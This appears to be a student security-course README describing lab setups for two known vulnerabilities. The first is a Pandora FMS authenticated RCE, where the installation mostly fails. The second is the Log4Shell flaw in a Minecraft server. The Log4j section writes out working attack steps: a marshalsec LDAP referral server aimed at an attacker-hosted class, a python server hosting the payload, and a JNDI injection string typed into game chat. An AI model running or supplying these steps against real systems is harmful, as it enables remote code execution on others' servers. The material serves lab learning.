# Pandora FMS
<p align="center">
<img src="https://github.com/MicahKezar/SEC-480/assets/71364527/e3ac26f1-2506-476d-a4ee-acef51114e1c" data-canonical-src="https://github.com/MicahKezar/SEC-480/assets/71364527/e3ac26f1-2506-476d-a4ee-acef51114e1c" width="500" height="500" />
</p>



## What is Pandora FMS? 
Pandora FMS is a network monitoring tool that allows you to see the status and performance across various devices and applications. It supports both Windows and Linux installations. There are various Pros and Cons to using Pandora FMS.

### Pros:
- Highly Customizable
- Scalable
- Notifications
- Community Edition (Free)
- Good Documentation provided by Pandora FMS

### Cons:
- VERY Complex Configuration
- Potentially Resource Intensive
- Complex UI
- No Third Party Integration
- Small Community surrounding Pandora FMS

## Remote Code Execution
In Pandora FMS v7.0NG.742, there is an [Authenticated Remote Code Execution exploit](https://www.exploit-db.com/exploits/50961) that allows authenticated administrators to upload malicious PHP scripts, and execute them via base64 decoding of the file location. This is a pretty massive vulnerability that has exploits crafted for it.

## Installing Pandora FMS v7.0NG.742
[Here](https://sourceforge.net/projects/pandora/files/Pandora%20FMS%207.0NG/742_FIX_PERL2020/) is the link to the specific version of Pandora FMS we need. You can select from Debian/Ubuntu, CentOS, SUSE, Windows, or you can Tarball it. For this project in specific, we will be running Ubuntu 22.04.

Once your file (in this case, .deb) is done installing, we can run these commands:
```
sudo apt-get -f install
sudo dpkg -i pandorafms.agent_unix_7.0NG.742.deb
```

Now we need to make sure a few services are installed so Pandora can work properly.

### Install Apache2
```
sudo apt-get update
sudo apt install apache2
```

Now we need to make sure it's running.
```
sudo systemctl start apache2.service
sudo systemctl status apache2.service
```

### Install MariaDB (No Longer Supported. See Below)
```
sudo apt install mariadb-server mariadb-client
sudo systemctl start mariadb.service
sudo systemctl status mariadb.service
sudo mysql_secure_installation
sudo systemctl mysql restart
```
Now we need to configure the Database

```
sudo mysql -u root -p
USE mysql;
UPDATE USER SET plugin='mysql_native_password' WHERE User='root';
FLUSH PRIVILEGES;
EXIT;
sudo nano /etc/pandora/pandora_server.conf
```

### Setting Up Database
Now we can log in to mysql with ```mysql -u root -p```
From here, we can do:
```
USE mysql; 
UPDATE user SET plugin='mysql_native_password' WHERE User='root';
FLUSH PRIVILEGES;
EXIT;
```

### Installing PHP 7.2-FPM + Modules
```
sudo apt-get install software-properties-common
sudo add-apt-repository ppa:ondrej/php
sudo apt update
sudo nano /etc/php/7.2/apache2/php.ini
sudo apt install php7.2 php7.2-common php7.2-gmp php7.2-curl php7.2-mbstring php7.2-xmlrpc php7.2-mysql php7.2-gd php7.2-bcmath php7.2-xml php7.2-cli php7.2-zip _**php-php-gettext**_ php-pear php7.2-zip php7.2-sqlite3 php7.2-snmp php-db graphviz php7.2-curl php7.2-ldap dbconfig-common
```
[php-php-gettext](http://ports.ubuntu.com/pool/universe/p/php-gettext/php-php-gettext_1.0.12-5_all.deb) is highlighted in the command above because it cannot be installed with apt. It is a needed service, so we have to download the .deb manually. This has to be `wget`ted, and `dpkg`ed.

php-php-gettext may also require [php-gettext](http.us.debian.org/debian/pool/main/p/php-gettext/php-gettext_1.0.12-0.1_all.deb).




### MariaDB / MySQL (Cont.)
As of now, Pandora FMS no longer supports MariaDB. Instead, It now only supports MySQL Native. This explains why my installation for Pandora Console just BARELY failed.

<img width="388" alt="image" src="https://github.com/MicahKezar/SEC-480/assets/71364527/dc5e3924-4b8b-4249-88ea-8822b914cff4">

Installing and setting up the database of the most recent version of MySQL creates even MORE database conflicts within the Pandora Console Installation.

<img width="617" alt="image" src="https://github.com/MicahKezar/SEC-480/assets/71364527/feec7493-bad2-4a7c-a80f-a033e9eab300">

By now, I've spent about 10-12 hours on this project. My last resort was to install the version of MariaDB that came out roughly when the exploited version of PandoraFMS Came out, back when it was still supported. However, MariaDB-10.1.44 is a .tar.gz file. I had no idea how hard it was to install a service from a tarball. I ended up bricking my VM and had to restart. 

[Video Proof](https://drive.google.com/file/d/1rtR9QwaKzjQYrwV9Q4gl2t4NJiNIN_eP/view?usp=sharing) (At this point, I'm about 12-14 hours deep.)

# Minecraft Log4J
Log4J is an open-source logging software specifically developed for applications created with the Java framework. In this case, Minecraft is an application created with Java. 

### Pros
* Well-written logs offers quick debugging, easy maintenance, and structured storage of an application's runtime information.

### Cons
* It can slow down an application. If too verbose, it can cause scrolling blindness.

## Exploit 
The game’s chat was being logged using Log4j and, if users entered malicious code into the chat, it led to remote code execution (RCE). 

1. from the attacker run the command to execute RCE

       java -cp target/marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefSerer "http://<attacker ip>:8000/#Log4jRCE"

![image](https://github.com/MicahKezar/SEC-480/assets/70959569/bb613685-bc98-4d5b-ac51-54a25acbaa98)

2. On attacker start python http server

        python3 -m http.server

![image](https://github.com/MicahKezar/SEC-480/assets/70959569/5bfdcd8e-3c3a-4443-adfc-88bc2f09bf91)

3. On the minecraft connected to the target server run the ldap command to point to the attacker:

       (jndi:ldap://<attacker ip>:1389/Log4jRCE)

![image](https://github.com/MicahKezar/SEC-480/assets/70959569/5384e011-9bcd-416c-bb62-a6149a2ae56f)

![image](https://github.com/MicahKezar/SEC-480/assets/70959569/8c7ff0f5-21d2-4440-b02f-1a018d2e8ea0)
Above is the content of the Log4jRCE exploit file.

![image](https://github.com/MicahKezar/SEC-480/assets/70959569/18eb5780-425d-40bd-b270-b3b1e168f5b2)
Above is the result of a successful exploitation of Log4jRCE.

### Installation
1. Download and install Vanilla Minecraft server versions 1.8.8
2. Download and install jdk-8u181 on both the attacker and server host
  
        tar -xf jdk-8u181-linux-x64.tar.gz
        sudo update-alternatives --install "/usr/bin/java" "java" "/usr/lib/jvm/jdk1.8.0_181/bin/java" 1
        sudo update-alternatives --install "/usr/bin/javac" "javac" "/usr/lib/jvm/jdk1.8.0_181/bin/javac" 1
        sudo update-alternatives --install "/usr/bin/javaws" "javaws" "/usr/lib/jvm/jdk1.8.0_181/bin/javaws" 1
        sudo update-alternatives --config java
        sudo update-alternatives --config javac
        sudo update-alternatives --config javaws

3. On attacker Download Log4j exploit payload
      
       git clone https://github.com/mbechler/marshalsec.git

# Video 
https://drive.google.com/file/d/1ic3KhVA0gCQNzf2EhYqojsXy2vlhxpj7/view?usp=sharing